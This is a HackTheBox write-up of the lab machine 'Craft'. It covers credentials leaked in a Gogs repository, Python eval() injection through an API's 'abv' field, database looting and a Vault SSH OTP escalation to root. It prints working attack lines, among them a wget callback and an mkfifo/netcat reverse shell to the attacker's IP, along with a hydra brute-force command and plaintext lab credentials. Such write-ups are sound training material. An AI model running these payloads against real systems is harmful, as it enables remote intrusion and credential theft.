---
description: >-
  Craft HackTheBox Medium Linux machine writeup covering Gogs credential
  recovery, API remote code execution, Docker database access, SSH key reuse,
  and Vault SSH OTP privilege escalation.
icon: linux
---

# Craft HackTheBox Writeup: API RCE and Vault SSH OTP

{% embed url="https://app.hackthebox.com/machines/crafts" %}

{% hint style="warning" %}
**Skills:**

* Port scanning and virtual-host discovery
* Gogs source-code review and credential recovery
* Authenticated API remote code execution
* Docker database access, SSH key reuse, and Vault SSH OTP escalation
{% endhint %}

## Reconnaissance

### Workspace setup

Create directories for scan results, content discovery, scripts, and exploits. Then verify the target responds:

{% code overflow="wrap" %}
```bash
mkdir -p {nmap,content,script,exploit}

ping -c 1 10.129.1.162
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3352).png" alt=""><figcaption></figcaption></figure>

### Port scanning

Run a full TCP scan to identify open ports:

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -vvv --min-rate 5000 10.129.1.162 -oG allPorts
```
{% endcode %}

The scan identifies ports `22`, `443`, and `6022`.

> 22,443,6022

<figure><img src="../../.gitbook/assets/image (3353).png" alt=""><figcaption></figcaption></figure>

Perform a targeted service and version scan:

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,443,6022 10.129.1.162 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3354).png" alt=""><figcaption></figcaption></figure>

### Virtual-host discovery

Add the discovered Craft hostnames to `/etc/hosts`:

{% code overflow="wrap" %}
```bash
echo '10.129.1.162 craft.htb api.craft.htb gogs.craft.htb vault.craft.htb' >> /etc/hosts 
```
{% endcode %}

### Gogs source-code review

The Gogs issues contain a `curl` request with a Craft API token:

{% code overflow="wrap" %}
```bash
curl -H 'X-Craft-API-Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoidXNlciIsImV4cCI6MTU0OTM4NTI0Mn0.-wW1aJkLQDOE-GP5pQd3z_BJTe2Uo0jJ_mQ238P5Dqw' -H "Content-Type: application/json" -k -X POST https://api.craft.htb/api/brew/ --data '{"name":"bullshit","brewer":"bullshit", "style": "bullshit", "abv": "15.0"}'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3355).png" alt=""><figcaption></figcaption></figure>

The token is expired. However, the same user's deleted test file contains valid credentials:

{% code overflow="wrap" %}
```bash
response = requests.get('https://api.craft.htb/api/auth/login',  auth=('dinesh', '4aUh0A8PbVJxgd'), verify=False)
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3356).png" alt=""><figcaption></figcaption></figure>

Authenticate at `https://api.craft.htb/api/auth/login` with these credentials to obtain a fresh JWT:

{% code overflow="wrap" %}
```bash
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3Mjc2NzA2fQ.vMsD_lgh1x9cKXv1_tZTPVkjkwIaHyqv4tKibxJVanM
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3357).png" alt=""><figcaption></figcaption></figure>

Verify that the refreshed token is valid:

{% code overflow="wrap" %}
```bash
curl -H 'X-Craft-API-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3Mjc2NzA2fQ.vMsD_lgh1x9cKXv1_tZTPVkjkwIaHyqv4tKibxJVanM' -H "Content-Type: application/json" -k https://api.craft.htb/api/auth/check
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3358).png" alt=""><figcaption></figcaption></figure>

### API remote code execution

Reviewing the source code shows that the `abv` parameter reaches `eval()`. This provides a remote code execution path.

<figure><img src="../../.gitbook/assets/image (3359).png" alt=""><figcaption></figcaption></figure>

The API documentation shows that `POST /api/brew/` accepts the following fields when updating an existing brew:

<figure><img src="../../.gitbook/assets/image (3361).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
curl -k -X POST 'https://api.craft.htb/api/brew/' \
  -H 'X-Craft-API-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3Mjc3MzY4fQ.SfaAqsKleUbaiGA9WnVneFKMt48-s9aI2FOkCk_JqCU' \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{
    "id": 12,
    "brewer": "10 Barrel Brewing Company",
    "name": "Pub Beer",
    "style": "American Pale Lager",
    "abv": "0.3"
  }
```
{% endcode %}

The API returns `null`, confirming that the update request was accepted.

<figure><img src="../../.gitbook/assets/image (3362).png" alt=""><figcaption></figcaption></figure>

Inject an operating-system command through the vulnerable `abv` parameter. Start by confirming execution with a `wget` callback:

{% code overflow="wrap" %}
```bash
curl -k -X POST 'https://api.craft.htb/api/brew/' \
  -H 'X-Craft-API-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3Mjc4Mzc3fQ.JDP3Hlg2OHcXISpPt8N_kSdkVdcDOu-sVh-wHQdBeis' \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/json' \
  -d "{\"id\":12,\"brewer\":\"10 Barrel Brewing Company\",\"name\":\"Pub Beer\",\"style\":\"American Pale Lager\",\"abv\":\"__import__('os').system('wget http://10.10.14.40:8000')\"}"
```
{% endcode %}

y nos llega el wget&#x20;

<figure><img src="../../.gitbook/assets/image (3363).png" alt=""><figcaption></figcaption></figure>

Start a listener on port `443`:

{% code overflow="wrap" %}
```bash
nc -nvlp 443
```
{% endcode %}

Use the following reverse shell payload:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.40 443 >/tmp/f
```

Submit the payload through the same endpoint:

{% code overflow="wrap" %}
```bash
curl -k -X POST 'https://api.craft.htb/api/brew/' \
  -H 'X-Craft-API-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3Mjc4Mzc3fQ.JDP3Hlg2OHcXISpPt8N_kSdkVdcDOu-sVh-wHQdBeis' \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/json' \
  -d "{\"id\":0,\"brewer\":\"x\",\"name\":\"x\",\"style\":\"x\",\"abv\":\"__import__('os').system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.40 443 >/tmp/f')\"}"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3364).png" alt=""><figcaption></figcaption></figure>

### Database credential recovery

The application `settings.py` file contains database credentials and a secret:

* craft
* qLGockJ6G2J75O
* secret: hz66OCkDtv8G6D

<figure><img src="../../.gitbook/assets/image (3365).png" alt=""><figcaption></figcaption></figure>

Connect to the internal MySQL instance from the container:

{% code overflow="wrap" %}
```bash
python3 -c 'import pymysql; conn = pymysql.connect(host="172.20.0.4", user="craft", password="qLGockJ6G2J75O", db="craft"); cursor = conn.cursor(); cursor.execute("show tables;"); print(cursor.fetchall())'
```
{% endcode %}

The database contains the `user` and `brew` tables.

<figure><img src="../../.gitbook/assets/image (3366).png" alt=""><figcaption></figcaption></figure>

Enumerate the `user` table:

{% code overflow="wrap" %}
```bash
select * from user;

python3 -c 'import pymysql; conn = pymysql.connect(host="172.20.0.4", user="craft", password="qLGockJ6G2J75O", db="craft"); cursor = conn.cursor(); cursor.execute("select * from user;"); print(cursor.fetchall())'
```
{% endcode %}

This reveals the following credentials:

{% code overflow="wrap" %}
```bash
dinesh:4aUh0A8PbVJxgd
ebachman:llJ77D8QFkLPQB
gilfoyle:ZEU3N8WNM2rh4T
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3367).png" alt=""><figcaption></figcaption></figure>

### SSH access as gilfoyle

Test the recovered credentials against SSH:

{% code overflow="wrap" %}
```bash
hydra -L users.txt -P passwords.txt ssh://10.129.1.162
```
{% endcode %}

None of the recovered passwords work for SSH.

<figure><img src="../../.gitbook/assets/image (3368).png" alt=""><figcaption></figcaption></figure>

The Gogs project for `gilfoyle` exposes an `id_rsa` SSH private key.

<figure><img src="../../.gitbook/assets/image (3369).png" alt=""><figcaption></figcaption></figure>

Use the recovered private key to connect as `gilfoyle` and retrieve the user flag:

{% code overflow="wrap" %}
```bash
ssh gilfoyle@10.129.1.162 -i id_rsa
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3370).png" alt=""><figcaption></figcaption></figure>

### Vault SSH OTP privilege escalation

The same Gogs project contains a Vault SSH secrets-engine configuration:

{% code overflow="wrap" %}
```bash
#!/bin/bash

# set up vault secrets backend

vault secrets enable ssh

vault write ssh/roles/root_otp \
    key_type=otp \
    default_user=root \
    cidr_list=0.0.0.0/0
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3371).png" alt=""><figcaption></figcaption></figure>

Request a one-time password for the target host:

{% code overflow="wrap" %}
```bash
vault write ssh/creds/root_otp ip=10.129.1.162
```
{% endcode %}

Vault returns a temporary OTP:

* 02278ea3-4bfa-b5bd-9ce8-268d2f3c6ce8

<figure><img src="../../.gitbook/assets/image (3372).png" alt=""><figcaption></figcaption></figure>

Connect as `root` and enter the generated OTP when prompted:

{% code overflow="wrap" %}
```bash
ssh root@10.129.1.162

02278ea3-4bfa-b5bd-9ce8-268d2f3c6ce8
```
{% endcode %}

Retrieve the root flag:

<figure><img src="../../.gitbook/assets/image (3373).png" alt=""><figcaption></figcaption></figure>
